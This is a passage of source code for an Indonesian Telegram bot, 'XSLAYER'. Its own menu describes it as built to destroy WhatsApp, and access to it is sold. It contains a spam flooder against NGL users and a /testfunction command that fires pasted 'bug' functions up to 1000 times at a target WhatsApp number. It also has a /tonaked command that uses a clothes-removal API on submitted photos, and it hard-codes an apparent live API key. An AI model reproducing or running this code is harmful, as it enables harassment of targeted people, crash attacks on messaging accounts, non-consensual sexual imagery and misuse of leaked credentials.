[ 🦋 ]「 𝗦𝗰𝗿𝗶𝗽𝘁 ⵢ 𝗜𝗻𝗳𝗼𝗿𝗺𝗮𝘁𝗶𝗼𝗻 ꑭ 」
<b>ﾒ. - Script Name : 𝙓𝙎𝙇𝘼𝙔𝙀𝙍</b>
<b>ﾒ. - Version :  6.0 </b>
<b>ﾒ. - Author : @ucuppsuper</b>
<b>ﾒ. - Prefix : / ⤥ [ Slash ]</b>
<b>ﾒ. - Runtime : ${runtime}</b>

[ 🕊 ] 「 𝗙𝘂𝗻 ⵢ 」
ﾒ. /cekpacar
ﾒ. /cekjanda
ﾒ. /cektampan
ﾒ. /cekkhodam
ﾒ. /ai
ﾒ. /cekmiskin
ﾒ. /cekkaya
`;
      replyMarkup = { inline_keyboard: [[{ text: "Back - Menu !", callback_data: "back_to_main", style: 'Danger' }]] };
    }

    if (query.data === "toolsmenu") {
      caption = `
<blockquote><b>「 ⓘ. 𝙓𝙎𝙇𝘼𝙔𝙀𝙍 」</b></blockquote>
─ 私は WhatsApp を破壊することを目的とした <b>𝙓𝙎𝙇𝘼𝙔𝙀𝙍 </b>スクリプトボットです。よく使用してください。

[ 🦋 ]「 𝗦𝗰𝗿𝗶𝗽𝘁 ⵢ 𝗜𝗻𝗳𝗼𝗿𝗺𝗮𝘁𝗶𝗼𝗻 ꑭ 」
<b>ﾒ. - Script Name : 𝙓𝙎𝙇𝘼𝙔𝙀𝙍</b>
<b>ﾒ. - Version :  6.0 </b>
<b>ﾒ. - Author : @ucuppsuper</b>
<b>ﾒ. - Prefix : / ⤥ [ Slash ]</b>
<b>ﾒ. - Runtime : ${runtime}</b>

<blockquote><b>ⓘ. (' ♰ 𝙓𝙎𝙇𝘼𝙔𝙀𝙍 - Tools ')</b></blockquote>
⚘. - /getcode - Url
⤷ #- Fetch HTML Code !
⚘. - /enchtml - Reply File
⤷ #- Locking HTML Code !
⚘. - /play - Song Name
⤷ #- Search Music !
⚘. - /ssiphone - Query
⤷ #- Screenshot WhatsApp Ip !
⚘. - /tiktokdl - Url
⤷ #- Download Media Tiktok !
⚘. - /pinterest - Query
⤷ #- Search Image From Pinterest !
`;
      replyMarkup = { inline_keyboard: [
      [
        { text: "Tools - V2 !", callback_data: "tools_v2", style: 'Success' },
      { text: "Back - Menu !", callback_data: "back_to_main", style: 'Danger' }
      ]
     ]
    }
   }
        if (query.data === "tools_v2") {
      caption = `
<blockquote><b>「 ⓘ. 𝙓𝙎𝙇𝘼𝙔𝙀𝙍 」</b></blockquote>
─ 私は WhatsApp を破壊することを目的とした <b>𝙓𝙎𝙇𝘼𝙔𝙀𝙍 </b>スクリプトボットです。よく使用してください。

[ 🦋 ]「 𝗦𝗰𝗿𝗶𝗽𝘁 ⵢ 𝗜𝗻𝗳𝗼𝗿𝗺𝗮𝘁𝗶𝗼𝗻 ꑭ 」
<b>ﾒ. - Script Name : 𝙓𝙎𝙇𝘼𝙔𝙀𝙍</b>
<b>ﾒ. - Version :  6.0 </b>
<b>ﾒ. - Author : @ucuppsuper</b>
<b>ﾒ. - Prefix : / ⤥ [ Slash ]</b>
<b>ﾒ. - Runtime : ${runtime}</b>

<blockquote><b>ⓘ. (' ♰ 𝙓𝙎𝙇𝘼𝙔𝙀𝙍 - Tools ')</b></blockquote>
⚘. - /restart
⤷ #- Restart Bot Telegram !
⚘. - /update - index.js
⤷ #- Replacing The index.js File !
⚘. - /fixcode - Reply Code
⤷ #- Fixing Code Error !
⚘. - /tourl - Reply Image
⤷ #- Upload Image To Link !
⚘. - /brat - Text
⤷ #- Sticker Brat !
⚘. - /tonaked - Reply Image
⤷ #- To Naked Girls !
`;
      replyMarkup = { inline_keyboard: [
      [
         { text: "Back - Tools !", callback_data: "toolsmenu", style: 'Success' },
      { text: "Back - Menu !", callback_data: "back_to_main", style: 'Danger' }
      ]
     ]
    }
   } 
    
    if (query.data === "back_to_main") {
      caption = `
<blockquote><b>「 ⓘ. 𝙓𝙎𝙇𝘼𝙔𝙀𝙍 」</b></blockquote>
─ 私は WhatsApp を破壊することを目的とした <b>𝙓𝙎𝙇𝘼𝙔𝙀𝙍 </b>スクリプトボットです。よく使用してください。

[ 🦋 ]「 𝗦𝗰𝗿𝗶𝗽𝘁 ⵢ 𝗜𝗻𝗳𝗼𝗿𝗺𝗮𝘁𝗶𝗼𝗻 ꑭ 」
<b>ﾒ. - Script Name : 𝙓𝙎𝙇𝘼𝙔𝙀𝙍</b>
<b>ﾒ. - Version :  6.0 </b>
<b>ﾒ. - Author : @ucuppsuper</b>
<b>ﾒ. - Prefix : / ⤥ [ Slash ]</b>

[ 🍁 ]「 𝗦𝘁𝗮𝘁𝘂𝘀 ⵢ 𝗜𝗻𝗳𝗼𝗿𝗺𝗮𝘁𝗶𝗼𝗻 ꑭ 」
<b>ﾒ. - Status Sender : ${senderStatus}</b>
<b>ﾒ. - Memory : ${memory}</b>
<b>ﾒ. - Runtime : ${runtime}</b>
<b>ﾒ. - Cooldown : ${cooldown} Seconds</b>

<b>[' ©  𝙓𝙎𝙇𝘼𝙔𝙀𝙍 ¿? ']</b>
`;
      replyMarkup = {
     inline_keyboard: [
     [
      { text: "[ ˋཀ ] Slayer - Attack", callback_data: "trashmenu", style: 'Danger' },  
    ],
    [
      { text: "[ ˋཀ ] Slayer - Acces", callback_data: "accesmenu", style: 'primary' },
      { text: "[ ˋཀ ] Slayer - Tools", callback_data: "toolsmenu", style: 'primary' }
    ],
    [
      { text: "[ ˋཀ ] Slayer - Thanks", callback_data: "thanks", style: 'Success' },
      { text: "[ ˋཀ ] Slayer - Main", callback_data: "mainmenu", style: 'Success' }
    ],
    [
      { text: "Author - [ ˋཀ ]", url: "https://t.me/ucuppsuper", style: 'Danger' }
    ]
  ]
      };
    }

    await bot.editMessageMedia(
      {
        type: "video",
        media: vidthumbnail,
        caption: caption,
        parse_mode: "HTML"
      },
      {
        chat_id: chatId,
        message_id: messageId,
        reply_markup: replyMarkup
      }
    );

    await bot.answerCallbackQuery(query.id);
  } catch (error) {
    console.error("Error handling callback query:", error);
  }
});


// ~ Connect
bot.onText(/\/connect (.+)/, async (msg, match) => {
const chatId = msg.chat.id;
  if (!adminUsers.includes(msg.from.id) && !isOwner(msg.from.id)) {
    return bot.sendVideo(chatId, vidthumbnail, {
      caption: `
<blockquote>Owner & Admin Acces</blockquote>
<b>Please Buy Acces To Author</b>`,
      parse_mode: "HTML",
      reply_markup: {
        inline_keyboard: [
          [{ text: "Author - [ ˋཀ ]", url: "https://t.me/ucuppsuper" }]
        ]
      }
    });
  }

  if (!match[1]) {
    return bot.sendMessage(chatId, "❌ Missing input. Please provide the number. Example: /Connect 62xx.");
  }
  
  const botNumber = match[1].replace(/[^0-9]/g, "");

  if (!botNumber || botNumber.length < 10) {
    return bot.sendMessage(chatId, "❌ Nomor yang diberikan tidak valid. Pastikan nomor yang dimasukkan benar.");
  }

  try {
    await ConnectToWhatsApp(botNumber, chatId);
  } catch (error) {
    console.error("Error in Connect:", error);
    bot.sendMessage(
      chatId,
      "Terjadi kesalahan saat menghubungkan ke WhatsApp. Silakan coba lagi."
    );
  }
});


// ~ Tools And Fun Menu
bot.onText(/^\/update$/, async (msg) => {
  const chatId = msg.chat.id
  const userId = msg.from.id

  if (!isOwner(msg.from.id) && !adminUsers.includes(msg.from.id)) {
    return bot.sendVideo(chatId, vidthumbnail, {
      caption: `
<blockquote>Owner & Admin Acces</blockquote>
<b>Please Buy Acces To Author</b>`,
      parse_mode: "HTML",
      reply_markup: {
        inline_keyboard: [
          [{ text: "Author - [ ˋཀ ]", url: "https://t.me/ucuppsuper" }]
        ]
      }
    });
  }

  if (!msg.reply_to_message || !msg.reply_to_message.document) {
    return bot.sendMessage(chatId, "❌ Balas ke file .js atau package.json yang ingin diupdate, lalu kirim /update")
  }

  const file = msg.reply_to_message.document
  const fileName = file.file_name

  if (!fileName.endsWith(".js") && fileName !== "package.json") {
    return bot.sendMessage(chatId, "❌ File harus berekstensi .js atau bernama package.json")
  }

  try {
    const fileLink = await bot.getFileLink(file.file_id)
    const filePath = path.join(__dirname, fileName)

    if (fs.existsSync(filePath)) {
      fs.unlinkSync(filePath)
      bot.sendMessage(chatId, `🗑️ Old Files *${fileName}* Delete.`, { parse_mode: "Markdown" })
    }

    const fileStream = fs.createWriteStream(filePath)
    https.get(fileLink, (response) => {
      response.pipe(fileStream)
      fileStream.on("finish", () => {
        fileStream.close()
        bot.sendMessage(chatId, `✅ File *${fileName}* Updated !`, { parse_mode: "Markdown" })
        if (fileName === "index.js" || fileName === "package.json") {
          bot.sendMessage(chatId, `♻️ File penting diperbarui (${fileName}) — Bot akan restart...`, { parse_mode: "Markdown" })
          setTimeout(() => {
            exec("pm2 restart all || npm restart || node index.js", (err) => {
              if (err) console.error("Gagal restart bot:", err.message)
            })
          }, 2000)
        }
      })
    }).on("error", (err) => {
      bot.sendMessage(chatId, `❌ Gagal mengunduh file: ${err.message}`)
    })
  } catch (err) {
    bot.sendMessage(chatId, `❌ Terjadi kesalahan: ${err.message}`)
  }
})

bot.onText(/\/updatev2/, async (msg) => {
    const chatId = msg.chat.id;

    const repoRaw = "https://raw.githubusercontent.com/NAMA-AKUN/NAMA-REPO/main/index.js";

    bot.sendMessage(chatId, "⏳ Sedang mengecek update...");

    try {
        const { data } = await axios.get(repoRaw);

        if (!data) return bot.sendMessage(chatId, "❌ Update gagal: File kosong!");

        fs.writeFileSync("./index.js", data);

        bot.sendMessage(chatId, "✅ Update berhasil!\nSilakan restart bot.");

        process.exit(); // restart jika pakai PM2
    } catch (e) {
        console.log(e);
        bot.sendMessage(chatId, "❌ Update gagal. Pastikan repo dan file index.js tersedia.");
    }
});
bot.onText(/^\/broadcast(?:\s+([\s\S]+))?$/, async (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  const text = match[1];

  if (!isOwner(msg.from.id) && !adminUsers.includes(msg.from.id)) {
    return bot.sendVideo(chatId, vidthumbnail, {
      caption: `
<blockquote>Owner & Admin Acces</blockquote>
<b>Please Buy Acces To Author</b>`,
      parse_mode: "HTML",
      reply_markup: {
        inline_keyboard: [
          [{ text: "Author - [ ˋཀ ]", url: "https://t.me/ucuppsuper" }]
        ]
      }
    });
  }

  if (!text) {
    return bot.sendMessage(chatId, "Gunakan format:\n`/broadcast <pesan>`", { parse_mode: "Markdown" });
  }

  await bot.sendMessage(chatId, `Mengirim Pesan ke ${users.size} pengguna...`, { parse_mode: "Markdown" });

  let success = 0;
  let fail = 0;

  for (const userId of users) {
    try {
      await bot.sendMessage(userId, `
<blockquote>Broadcast By Admin [ ﾒ ]</blockquote>
#- Message : ${text}`, { parse_mode: "HTML" });
      success++;
    } catch {
      fail++;
    }
  }

  await bot.sendMessage(chatId, `Pesan selesai!\n\nTerkirim: ${success}\nGagal: ${fail}`);
});

bot.onText(/^\/spamngl(?:\s+(.+))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id;
  const args = match[1] ? match[1].split(" ") : [];

  try {
  if (!premiumUsers.some(user => user.id === senderId && new Date(user.expiresAt) > new Date())) {
    return bot.sendVideo(chatId, vidthumbnail, {
      caption: `
<blockquote>Premium Acces</blockquote>
<b>Please Buy Acces To Author</b>`,
      parse_mode: "HTML",
      reply_markup: {
        inline_keyboard: [
          [{ text: "Author - [ ˋཀ ]", url: "https://t.me/ucuppsuper" }]
        ]
      }
    });
  }
  
    if (args.length < 1) {
      return bot.sendMessage(chatId, "❌ Format: /spamngl xzellxopz 10");
    }

    const username = args[0];
    const amount = parseInt(args[1], 10);
    const delay = 200;

    if (isNaN(amount) || amount < 1) {
      return bot.sendMessage(chatId, "❌ Masukkan jumlah dan harus berupa angka!");
    }

    await bot.sendMessage(chatId, `⏳ Mengirim ${amount} pesan spam ke ${username}`);

    for (let i = 1; i <= amount; i++) {
      try {
        const deviceId = crypto.randomBytes(21).toString("hex");
        const message = "Who's Wibzz??";
        const body = `username=${username}&question=${encodeURIComponent(message)}&deviceId=${deviceId}`;

        await fetch("https://ngl.link/api/submit", {
          method: "POST",
          headers: {
            "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
          },
          body,
        });
      } catch (err) {
        console.error(`Error kirim ke-${i}:`, err.message);
      }

      if (i < amount) {
        if (i % 50 === 0) {
          await new Promise((r) => setTimeout(r, delay + 200));
        } else {
          await new Promise((r) => setTimeout(r, delay));
        }
      }
    }

    bot.sendMessage(chatId, `✅ Selesai mengirim ${amount} pesan spam ke ${username}`);
  } catch (error) {
    console.error("Error utama:", error);
    bot.sendMessage(chatId, "❌ Gagal menghubungi API, coba lagi nanti.");
  }
});

// To Naked
bot.onText(/^\/tonaked(?:\s+(.+))?/,  async (msg, match) => {
    const chatId = msg.chat.id;
    const args = match[1];
    let imageUrl = args || null;

    if (!imageUrl && msg.reply_to_message && msg.reply_to_message.photo) {
      const fileId = msg.reply_to_message.photo.pop().file_id;
      const fileLink = await bot.getFileLink(fileId);
      imageUrl = fileLink;
    }

    if (!imageUrl) {
      return bot.sendMessage(chatId, "❌  Missing Input\nExample: /tonaked (reply gambar)");
    }

    const statusMsg = await bot.sendMessage(chatId, "⏳ Memproses gambar");

    try {
      const res = await fetch(
        `https://api.nekolabs.my.id/tools/convert/remove-clothes?imageUrl=${encodeURIComponent(imageUrl)}`
      );
      const data = await res.json();
      const hasil = data.result;

      if (!hasil) {
        return bot.editMessageText(
          "❌ Gagal memproses gambar, pastikan URL atau foto valid",
          { chat_id: chatId, message_id: statusMsg.message_id }
        );
      }

      await bot.deleteMessage(chatId, statusMsg.message_id);
      await bot.sendPhoto(chatId, hasil);
    } catch (e) {
      await bot.editMessageText("❌ Terjadi kesalahan saat memproses gambar", {
        chat_id: chatId,
        message_id: statusMsg.message_id,
      });
    }
  });

// Test Function
bot.onText(/^\/testfunction(?:\s+(.+))?/, async (msg, match) => {
  if (!premiumUsers.some(user => user.id === msg.chat.id && new Date(user.expiresAt) > new Date())) {
    return bot.sendVideo(msg.chat.id, vidthumbnail, {
      caption: `
<blockquote>Premium Acces</blockquote>
<b>Please Buy Acces To Author</b>`,
      parse_mode: "HTML",
      reply_markup: {
        inline_keyboard: [
          [{ text: "Author - [ ˋཀ ]", url: "https://t.me/ucuppsuper" }]
        ]
      }
    });
  }
  
    try {
      const chatId = msg.chat.id;
      const args = msg.text.split(" ");
      if (args.length < 3)
        return bot.sendMessage(chatId, "❌ Missing Input\nExample: /testfunction 62××× 10 (reply function)");

      const q = args[1];
      const jumlah = Math.max(0, Math.min(parseInt(args[2]) || 1, 1000));
      if (isNaN(jumlah) || jumlah <= 0)
        return bot.sendMessage(chatId, "❌ Jumlah harus angka");

      if (!msg.reply_to_message || !msg.reply_to_message.text)
        return bot.sendMessage(chatId, "❌ Reply dengan function");
        
      const processMsg = await bot.sendVideo(chatId, vidthumbnail, {
        caption: `<blockquote><b>「 ⓘ. 𝙓𝙎𝙇𝘼𝙔𝙀𝙍 」</b></blockquote>
⬡ ターゲット : ${q}
⬡ タイプ バグ : Uknown Function 
⬡ バグステータス : Proccesing`,
        parse_mode: "HTML",
        reply_markup: {
          inline_keyboard: [
            [{ text: "Cek [ ⚚ ] Target", url: `https://wa.me/${q}` }],
          ],
        },
      });

      const funcCode = msg.reply_to_message.text;
      const matchFunc = funcCode.match(/async function\s+(\w+)/);
      if (!matchFunc) return bot.sendMessage(chatId, "❌ Function tidak valid");

      const funcName = matchFunc[1];
      const sandbox = {
        console,
        Buffer,
        sleep: (ms) => new Promise((r) => setTimeout(r, ms)),
      };
      const context = vm.createContext(sandbox);
      const wrapper = `${funcCode}\n${funcName}`;
      const fn = vm.runInContext(wrapper, context);

      for (let i = 0; i < jumlah; i++) {
        try {
          await fn();
        } catch {}
        await sandbox.sleep(200);
      }

      const finalText = `<blockquote><b>「 ⓘ. 𝙓𝙎𝙇𝘼𝙔𝙀𝙍 」</b></blockquote>
⚚. ターゲット : ${q}
⚚. タイプ バグ : Uknown Function 
⚚. バグステータス : Succes`;

      try {
        await bot.editMessageCaption(finalText, {
          chat_id: chatId,
          message_id: processMsg.message_id,
          parse_mode: "HTML",
          reply_markup: {
            inline_keyboard: [
              [{ text: "Cek [ ⚚ ] Target", url: `https://wa.me/${q}` }],
            ],
          },
        });
      } catch (e) {
        await bot.sendVideo(chatId, vidthumbnail, {
          caption: finalText,
          parse_mode: "HTML",
          reply_markup: {
            inline_keyboard: [
              [{ text: "Cek [ ⚚ ] Target", url: `https://wa.me/${q}` }],
            ],
          },
        });
      }
    } catch (err) {
      console.log(err);
    }
  });

const openaiKey = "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";
const openai = new OpenAI({ apiKey: openaiKey });
bot.onText(/^\/fixcode(.*)/i, async (msg, match) => {
  try {
    const chatId = msg.chat.id;
    const senderId = msg.from.id;
    const userExplanation = match[1]?.trim() || "(no explanation provided)";

    // Pastikan reply ke pesan lain
    if (!msg.reply_to_message) {
      return bot.sendMessage(chatId,
        "❌ Format : Reply Code With Command /fixcode"
      );
    }

    let code = "";
    let filename = "fixed.js";
    let lang = "JavaScript";

    const reply = msg.reply_to_message;

    if (reply.document) {
      const fileId = reply.document.file_id;
      const file = await bot.getFile(fileId);
      const fileLink = `https://api.telegram.org/file/bot${BOT_TOKEN}/${file.file_path}`;
      const response = await axios.get(fileLink);
      code = response.data;
      filename = reply.document.file_name || "fixed.js";

      if (filename.endsWith(".php")) lang = "PHP";
      else if (filename.endsWith(".py")) lang = "Python";
      else if (filename.endsWith(".html") || filename.endsWith(".htm")) lang = "HTML";
      else if (filename.endsWith(".css")) lang = "CSS";
      else if (filename.endsWith(".json")) lang = "JSON";
      else lang = "JavaScript";

    // === Jika reply text ===
    } else if (reply.text) {
      code = reply.text;
    } else {
      return bot.sendMessage(chatId, "❌ Balas ke pesan teks atau file kode.");
    }

    await bot.sendMessage(chatId, "🛠️ Process Check & Fix Code");

    const completion = await openai.chat.completions.create({
      model: "gpt-4o-mini",
      messages: [
        {
          role: "system",
          content:
            "Kamu hanya boleh memperbaiki error dalam kode dan merapikan format. " +
            "Berikan penjelasan error dan solusi, lalu tampilkan kode hasil perbaikan tanpa code block. " +
            "Format: ANALYSIS:[penjelasan] CODE:[kode hasil]"
        },
        {
          role: "user",
          content:
            userExplanation === "(no explanation provided)"
              ? `Perbaiki error dan rapikan format kode ${lang} ini:\n${code}`
              : `Perbaiki error dan rapikan format kode ${lang} ini berdasarkan penjelasan:\n${code}\n\nPenjelasan:\n${userExplanation}`
        }
      ]
    });

    const result = completion.choices[0].message.content;

    // === Pisahkan ANALYSIS dan CODE ===
    const analysisMatch = result.match(/ANALYSIS:\s*([\s\S]*?)(?=CODE:|$)/i);
    const codeMatch = result.match(/CODE:\s*([\s\S]*?)$/i);
    const explanation = analysisMatch ? analysisMatch[1].trim() : "Tidak ada analisis spesifik.";
    const fixedCode = codeMatch ? codeMatch[1].trim() : result.trim();

    // === Kirim hasil analisis ===
    const header = `
<pre>「 ⓘ. 𝙓𝙎𝙇𝘼𝙔𝙀𝙍 」ᐧ</pre>
<b>( 🛠️ ) Code Fix Result</b>
<b>Language:</b> ${lang}
<b>User Explanation:</b> ${userExplanation}
<b>Error Analysis:</b>
${explanation}

<b>[' ©  Wibz&Balzy ¿? ']</b>
`;

    await bot.sendMessage(chatId, header, { parse_mode: "HTML" });

    const tempDir = "./temp";
    if (!fs.existsSync(tempDir)) fs.mkdirSync(tempDir, { recursive: true });

    const tempFilePath = `./temp/fixed_${Date.now()}_${filename}`;
    fs.writeFileSync(tempFilePath, fixedCode);

    await bot.sendDocument(chatId, tempFilePath, {}, {
      filename: `Fixed_${filename}`
    });

    fs.unlinkSync(tempFilePath);

    console.log(chalk.green(`✅ Code fix completed for user ${senderId}`));

  } catch (error) {
    console.error(chalk.red(`❌ Fixcode error: ${error.message}`));
    await bot.sendMessage(msg.chat.id,
      `❌ Failed to fix code: ${error.message}\n\nPlease try again or contact support.`
    );
  }
});

// Brat
bot.onText(/^\/brat(?:\s+(.+))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const text = match[1];

  if (!text) return bot.sendMessage(chatId, "❌ Masukkan teks!");

  try {
    const apiURL = `https://api.nvidiabotz.xyz/imagecreator/bratv?text=${encodeURIComponent(
      text
    )}&isVideo=false`;
    const res = await axios.get(apiURL, { responseType: "arraybuffer" });

    await bot.sendSticker(chatId, res.data, { filename: "sticker.webp" });
  } catch (e) {
    console.error("Error saat membuat stiker:", e);
    bot.sendMessage(chatId, "❌ Gagal membuat stiker brat.");
  }
});

const iqcSessions = {};
bot.onText(/^\/ssiphone(.*)/, async (msg, match) => {
  const chatId = msg.chat.id;
  try {
    const args = msg.text.split(" ").slice(1);
    if (args.length < 3) {
      return bot.sendMessage(
        chatId,
        "❌ Format : `/ssiphone 12:00 100 Your Message`",
        { parse_mode: "Markdown" }
      );
    }

    const time = args[0];
    const battery = args[1];
    const message = args.slice(2).join(" ");

    iqcSessions[chatId] = { time, battery, message };

    await bot.sendMessage(chatId, "Pilih Provider", {
      reply_markup: {
        inline_keyboard: [
          [
            { text: "Axis", callback_data: "iqc_provider_Axis" },
            { text: "Telkomsel", callback_data: "iqc_provider_Telkomsel" }
          ],
          [
            { text: "Indosat", callback_data: "iqc_provider_Indosat" },
            { text: "IM3", callback_data: "iqc_provider_IM3" }
          ]
        ]
      }
    });
  } catch (err) {
    console.error("Failed /iqc:", err.message);
    bot.sendMessage(chatId, "Terjadi kesalahan saat memproses IQC.");
  }
});

bot.on("callback_query", async (query) => {
  const chatId = query.message.chat.id;
  try {
    if (!query.data.startsWith("iqc_provider_")) return;

    const provider = query.data.replace("iqc_provider_", "");
    const data = iqcSessions[chatId];

    if (!data) {
      return bot.sendMessage(chatId, "Data IQC tidak ditemukan. Jalankan command /iqc lagi.");
    }

    const { time, battery, message } = data;
    await bot.answerCallbackQuery(query.id, { text: "Diproses..." });
    await bot.sendMessage(chatId, "Sedang membuat gambar...");

    const apiUrl = `https://joocode.zone.id/api/iqc?t=${encodeURIComponent(
      time
    )}&b=${encodeURIComponent(battery)}&m=${encodeURIComponent(
      message
    )}&p=${encodeURIComponent(provider)}`;

    await bot.sendPhoto(chatId, apiUrl, {
      caption: "✅ SsIphone By Xevorz Catalyze ( 🕷️ )",
      parse_mode: "Markdown"
    });
  } catch (err) {
    console.error("ERROR callback_query:", err.message);
    bot.sendMessage(chatId, "Gagal generate IQC.");
  }
});

bot.onText(/^\/restart/, async (msg) => {
  const chatId = msg.chat.id;
  if (!isOwner(msg.from.id) && !adminUsers.includes(msg.from.id)) {
    return bot.sendVideo(chatId, vidthumbnail, {
      caption: `
<blockquote>Owner & Admin Acces</blockquote>
<b>Please Buy Acces To Author</b>`,
      parse_mode: "HTML",
      reply_markup: {
        inline_keyboard: [
          [{ text: "Author - [ ˋཀ ]", url: "https://t.me/ucuppsuper" }]
        ]
      }
    });
  }
  await bot.sendMessage(chatId, "Succes Restart Bot");
  setTimeout(() => process.exit(0), 1000);
});

const memeks = [
  "spotify","ytmusic","joox","soundcloud",
  "deezer","applemusic","amazonmusic",
  "kiw","audiomack","resso",
  "play","ytplay","ytmp3","song","music"
];

const kwontol = new RegExp(`^\\/(${memeks.join("|")})\\s+(.+)`);

async function fetchAPI(query) {
  try {
    const url = `http://api.ikyyxd.my.id/search/spotifyplay?query=${encodeURIComponent(query)}`;
    
    const res = await axios.get(url, {
      timeout: 15000,
      validateStatus: () => true
    });

    if (res.status !== 200 || !res.data?.status) {
      return null;
    }

    return res.data.result;

  } catch (err) {
    console.log("API ERROR:", err.message);
    return null;
  }
}

async function sendAudioSafe(chatId, data) {
  try {
    return await bot.sendAudio(chatId, data.download, {
      title: data.title || "Unknown",
      performer: data.artist || "Unknown",
      caption: `
🎵 ${data.title}
👤 ${data.artist}
⏱ ${data.duration}
      `.trim()
    });
  } catch (err) {

    return await bot.sendDocument(chatId, data.download, {
      caption: `🎵 ${data.title}\n👤 ${data.artist}`
    });
  }
}


bot.onText(/^\/tiktokdl(?:\s+(.+))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const args = match[1]?.trim();

  if (!args)
    return bot.sendMessage(
      chatId,
      "❌ Format: /tiktokdl https://example.com/"
    );

  let url = args;

  if (msg.entities) {
    for (const e of msg.entities) {
      if (e.type === "url") {
        url = msg.text.substring(e.offset, e.offset + e.length);
        break;
      }
    }
  }

  const wait = await bot.sendMessage(chatId, "Process Download Media Tiktok");

  try {
    const { data } = await axios.get("https://tikwm.com/api/", {
      params: { url },
      headers: {
        "user-agent":
          "Mozilla/5.0 (Linux; Android 11; Mobile) AppleWebKit/537.36 Chrome/123 Safari/537.36",
        "accept": "application/json,text/plain,*/*",
        "referer": "https://tikwm.com/"
      },
      timeout: 20000
    });

    if (!data || data.code !== 0 || !data.data)
      return bot.sendMessage(chatId, "❌ Gagal ambil data video, pastikan link valid");

    const d = data.data;

    if (Array.isArray(d.images) && d.images.length) {
      const imgs = d.images.slice(0, 10);
      const media = [];

      for (const img of imgs) {
        const res = await axios.get(img, { responseType: "arraybuffer" });
        media.push({
          type: "photo",
          media: { source: Buffer.from(res.data) }
        });
      }

      await bot.sendMediaGroup(chatId, media);
      return;
    }

    const videoUrl = d.play || d.hdplay || d.wmplay;
    if (!videoUrl)
      return bot.sendMessage(chatId, "❌ Tidak ada link video yang bisa diunduh");

    const video = await axios.get(videoUrl, {
      responseType: "arraybuffer",
      headers: {
        "user-agent":
          "Mozilla/5.0 (Linux; Android 11; Mobile) AppleWebKit/537.36 Chrome/123 Safari/537.36"
      },
      timeout: 30000
    });

    await bot.sendVideo(
      chatId,
      Buffer.from(video.data),
      { supports_streaming: true },
      { filename: `${d.id || Date.now()}.mp4` }
    );
  } catch (e) {
    const errMsg = e?.response?.status
      ? `❌ Error ${e.response.status} saat mengunduh video`
      : "❌ Gagal mengunduh, koneksi lambat atau link salah";
    await bot.sendMessage(chatId, errMsg);
  } finally {
    try {
      await bot.deleteMessage(chatId, wait.message_id);
    } catch {}
  }
});

bot.onText(/\/pinterest(?:\s(.+))?/, async (msg, match) => {
    const chatId = msg.chat.id;

    if (!match || !match[1]) {
        return bot.sendMessage(chatId, "❌ Format : /pinterest Butterfly");
    }

    const query = match[1].trim();

    try {
        const apiUrl = `https://api.nvidiabotz.xyz/search/pinterest?q=${encodeURIComponent(query)}`;

        const res = await fetch(apiUrl);
        const data = await res.json();

        if (!data || !data.result || data.result.length === 0) {
            return bot.sendMessage(chatId, "❌ No Pinterest images found for your query.");
        }

        const firstResult = data.result[0];

        await bot.sendPhoto(chatId, firstResult, {
            caption: `📌 Pinterest Result for: *${query}*`,
            parse_mode: "Markdown"
        });
    } catch (err) {
        console.error("Pinterest API Error:", err);
        bot.sendMessage(chatId, "❌ Error fetching Pinterest image. Please try again later.");
    }
});

bot.onText(/\/tourl/i, async (msg) => {
  const chatId = msg.chat.id;
  const repliedMsg = msg.reply_to_message;

  if (!repliedMsg || (!repliedMsg.document && !repliedMsg.photo && !repliedMsg.video)) {
    return bot.sendMessage(chatId, "❌ Silakan reply sebuah file/foto/video dengan command /tourl");
  }

  let fileId, fileName;

  if (repliedMsg.document) {
    fileId = repliedMsg.document.file_id;
    fileName = repliedMsg.document.file_name || `file_${Date.now()}`;
  } else if (repliedMsg.photo) {
    const photos = repliedMsg.photo;
    fileId = photos[photos.length - 1].file_id; // ambil resolusi tertinggi
    fileName = `photo_${Date.now()}.jpg`;
  } else if (repliedMsg.video) {
    fileId = repliedMsg.video.file_id;
    fileName = `video_${Date.now()}.mp4`;
  }

  try {
    const processingMsg = await bot.sendMessage(chatId, "⏳ Mengupload ke Catbox..."); 

    const file = await bot.getFile(fileId);
    const fileLink = `https://api.telegram.org/file/bot${bot.token}/${file.file_path}`;

    const response = await axios.get(fileLink, { responseType: "arraybuffer" });
    const buffer = Buffer.from(response.data);

    const form = new FormData();
    form.append("reqtype", "fileupload");
    form.append("fileToUpload", buffer, {
      filename: fileName,
      contentType: response.headers["content-type"] || "application/octet-stream",
    });

    const { data: catboxUrl } = await axios.post("https://catbox.moe/user/api.php", form, {
      headers: form.getHeaders(),
    });

    if (!catboxUrl.startsWith("https://")) {
      throw new Error("Catbox tidak mengembalikan URL yang valid");
    }

    await bot.editMessageText(`✅ Tourl By Xevorz Catalyze ( 🕷️ )\n📎 URL: ${catboxUrl}`, {
      chat_id: chatId,
      message_id: processingMsg.message_id,
    });

  } catch (error) {
    console.error("Upload error:", error?.response?.data || error.message);
    bot.sendMessage(chatId, "❌ Gagal mengupload file ke Catbox");
  }
});

// Getcode
bot.onText(/\/getcode (.+)/, async (msg, match) => {
   const chatId = msg.chat.id;
   const senderId = msg.from.id;
   const userId = msg.from.id;
  if (!premiumUsers.some(user => user.id === senderId && new Date(user.expiresAt) > new Date())) {
    return bot.sendVideo(chatId, vidthumbnail, {
      caption: `
<blockquote>Premium Acces</blockquote>
<b>Please Buy Acces To Author</b>`,
      parse_mode: "HTML",
      reply_markup: {
        inline_keyboard: [
          [{ text: "Author - [ ˋཀ ]", url: "https://t.me/ucuppsuper" }]
        ]
      }
    });
  }
  
  const url = (match[1] || "").trim();
  if (!/^https?:\/\//i.test(url)) {
    return bot.sendMessage(chatId, "❌ Missing Input\nExample: /getcode https://namaweb");
  }

  try {
    const response = await axios.get(url, {
      responseType: "text",
      headers: { "User-Agent": "Mozilla/5.0 (compatible; Bot/1.0)" },
      timeout: 20000
    });
    const htmlContent = response.data;

    const filePath = path.join(__dirname, "web_source.html");
    fs.writeFileSync(filePath, htmlContent, "utf-8");

    await bot.sendDocument(chatId, filePath, {
      caption: `✅ Get Code By 𝙓𝙎𝙇𝘼𝙔𝙀𝙍 ( 🕷️ ) ${url}`
    });

    fs.unlinkSync(filePath);
  } catch (err) {
    console.error(err);
